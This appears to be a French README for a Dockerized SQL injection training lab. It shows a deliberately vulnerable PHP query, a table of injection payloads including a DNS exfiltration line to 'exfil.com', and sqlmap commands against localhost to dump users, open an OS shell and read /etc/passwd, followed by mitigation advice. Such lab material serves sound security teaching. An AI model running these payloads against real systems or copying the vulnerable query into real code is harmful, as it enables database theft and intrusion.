
# 💉 SQLi-Lab-Ultime : Guide Complet et Technique

---
GO VISITE : https://github.com/sqlmapproject/sqlmap.git
---

## 1. 🎯 Contexte et Objectif

Le projet **SQLi-Lab-Ultime** vous plonge dans un **laboratoire Dockerisé** dédié à l’étude avancée de l’**Injection SQL (SQLi)**. Vous y trouverez :

- Concepts et vecteurs d’attaque détaillés.
- Méthodologies manuelles et automatisées.
- Guide complet d’utilisation de **SQLMap** (inspiré de Kali Tools).
- Scénarios pratiques sur une cible fictive.
- Stratégies de mitigation et défense.

> ⚠️ **Usage strictement pédagogique ou sous autorisation légale**.

---

## 2. 🏗️ Architecture du Projet

```
SQLi-Lab-Ultime/
├── app/
│   ├── index.php            # Accueil
│   ├── search.php           # 🚩 Point vulnérable : `GET query`
│   └── config.php           # Connexion MySQLi
├── db/
│   └── init.sql             # Schéma + données fictives (`users`, `orders`)
├── sqlmap_tests/
│   ├── 01_detect.txt
│   ├── 02_union.txt
│   ├── 03_blind.txt
│   └── README.md            # Scénarios SQLMap
├── docker-compose.yml
├── Dockerfile
├── .env
├── installation.sh
├── README.md                # ← Ce fichier
└── LICENSE
```

---

## 3. 🔍 Analyse du Code Vulnérable

**search.php** extrait directement le paramètre utilisateur :

```php
require 'config.php';
$query = $_GET['query'] ?? '';
$sql = "SELECT * FROM users WHERE username = '$query'";
$res = mysqli_query($conn, $sql);
while ($row = mysqli_fetch_assoc($res)) {
    echo htmlspecialchars($row['username']) . "<br>";
}
```

- **Issue** : Absence de filtrage/paramétrage.
- **Consequence** : Injection de payloads SQL.

---

## 4. 📚 Vecteurs et Techniques d’Injection

| Type         | Description                              | Exemple Payload                         |
|--------------|------------------------------------------|-----------------------------------------|
| **Error-Based** | Exploite messages d’erreur SQL           | `' AND updatexml(1,concat(0x7e,(SELECT version()),0x7e),1) --+` |
| **Union-Based** | Injecte clause UNION SELECT             | `' UNION SELECT NULL,group_concat(table_name),NULL FROM information_schema.tables --+` |
| **Boolean Blind** | Infère par true/false without output   | `' AND (LENGTH(database())=8) --+`      |
| **Time Blind** | Infère via délais (`SLEEP()`)            | `' AND IF(LENGTH(database())=8,SLEEP(5),0) --+` |
| **Out-of-Band** | Extraction via DNS/HTTP exfiltration    | `LOAD_FILE(CONCAT('\\',(SELECT password FROM users LIMIT 1),'.exfil.com\a'))` |

---

## 5. 🎯 Exercice Pratique

### Cible fictive `AcmeCorp`

Base `users` :

| id | username | password_hash      | email                 |
|----|----------|--------------------|-----------------------|
| 1  | admin    | $2y$10$...         | admin@acmecorp.local  |
| 2  | user1    | $2y$10$...         | user1@client.com      |

---

## 6. 🛠️ Guide d’Utilisation de SQLMap

Inspiré de **Kali Tools**, voici la référence complète :

### 6.1 Détection de Vulnérabilité

```
sqlmap -u "http://localhost:8080/search.php?query=test"   --batch --level=1 --risk=1
```

- `-u`: URL cible.
- `--batch`: réponse automatique à toutes les questions.
- `--level`: profondeur des tests (1 à 5).
- `--risk`: risque des payloads (1 à 3).

### 6.2 Extraction de Bases de Données

```
sqlmap -u "http://localhost:8080/search.php?query=test"   --dbs
```

- `--dbs`: liste les bases.

### 6.3 Liste des Tables & Colonnes

```
sqlmap -u "http://localhost:8080/search.php?query=test"   -D acmecorp_db --tables
```
```
sqlmap -u "http://localhost:8080/search.php?query=test"   -D acmecorp_db -T users --columns
```

- `-D`: base.
- `-T`: table.
- `--columns`: colonnes.

### 6.4 Dump de Données

```
sqlmap -u "http://localhost:8080/search.php?query=test"   --dump -D acmecorp_db -T users
```

### 6.5 Techniques Avancées

- `--technique=BEUSTQ`: teste Error, Boolean, Union, Stacked, Time, Quration.
- `--tamper=space2comment,charencode`: contourne WAF.
- `--cookie="SESSION=abc"`: injection via cookies.
- `--headers="User-Agent: payload"`: injection dans entêtes.

### 6.6 Shell OS & Fichiers

```
sqlmap -u "http://localhost:8080/search.php?query=test"   --os-shell
```
```
sqlmap -u "http://localhost:8080/search.php?query=test"   --file-read="/etc/passwd"
```

---

## 7. 🛡️ Mitigation & Défense

1. **Requêtes Préparées** (PDO/MySQLi).  
2. **Validation Whitelist** des entrées.  
3. **Moindre Privilège** sur l’utilisateur BDD.  
4. **Masquage des erreurs** côté client.  
5. **WAF/IDS** et journaux détaillés.  

---

## 8. ⚖️ Légalité

- **Usage pédagogique uniquement**.  
- Autorisation légale ou universitaire requise.  
- Ne jamais déployer en production.  

---

## 9. 📚 Ressources

- [SQLMap Docs](https://sqlmap.org/)  
- [OWASP SQLi](https://owasp.org/www-community/attacks/SQL_Injection)  
- [Kali Tools - SQLMap](https://tools.kali.org/information-gathering/sqlmap)  

---

  
